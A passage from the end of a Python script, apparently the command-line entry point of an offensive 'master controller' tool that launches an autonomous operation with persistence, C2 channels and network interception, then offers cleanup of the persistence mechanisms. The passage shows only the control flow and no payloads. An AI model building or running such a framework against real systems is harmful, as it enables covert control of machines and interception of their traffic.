            print(f"\n{Fore.GREEN}[+] Report saved: {report_file}{Style.RESET_ALL}")
            return
        
        elif args.full or args.service:
            # Full autonomous operation
            print(f"{Fore.MAGENTA}[*] Starting {'SERVICE MODE' if args.service else 'FULL AUTONOMOUS'} operation...{Style.RESET_ALL}")
            
            # Update config based on arguments
            if args.no_persistence:
                controller.config['maintain_persistence'] = False
            if args.no_c2:
                controller.config['enable_c2'] = False
            if args.no_network:
                controller.config['enable_network_interception'] = False
            
            # Execute master operation
            results = controller.execute_master_operation()
            
            # Keep running if service mode or C2 active
            if args.service or (controller.c2_thread and controller.c2_thread.is_alive()):
                print(f"\n{Fore.CYAN}[*] Master Controller is running. C2 and network interception are active.{Style.RESET_ALL}")
                print(f"{Fore.CYAN}[*] Threat Intelligence Feed: {'RUNNING' if controller.threat_intel and controller.threat_intel.running else 'STOPPED'}{Style.RESET_ALL}")
                print(f"{Fore.CYAN}[*] Press Ctrl+C to exit...{Style.RESET_ALL}")
                try:
                    while controller.running:
                        time.sleep(1)
                except KeyboardInterrupt:
                    print(f"\n{Fore.YELLOW}[!] Shutting down...{Style.RESET_ALL}")
            else:
                input(f"\n{Fore.CYAN}[*] Press Enter to exit...{Style.RESET_ALL}")
        
        else:
            parser.print_help()
            return
            
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Operation interrupted by user{Style.RESET_ALL}")
    except Exception as e:
        print(f"\n{Fore.RED}[!] Operation error: {e}{Style.RESET_ALL}")
        import traceback
        if args.verbose:
            traceback.print_exc()
    finally:
        if not args.cleanup:
            # Ask before cleanup unless explicitly requested
            if args.verbose:
                response = input(f"\n{Fore.YELLOW}[?] Execute cleanup? (y/N): {Style.RESET_ALL}")
                if response.lower() == 'y':
                    controller.cleanup_operation(execute_rollback=True)
            else:
                # In service mode, don't cleanup automatically
                if not args.service:
                    controller.cleanup_persistence_mechanisms()

if __name__ == "__main__":
    main()
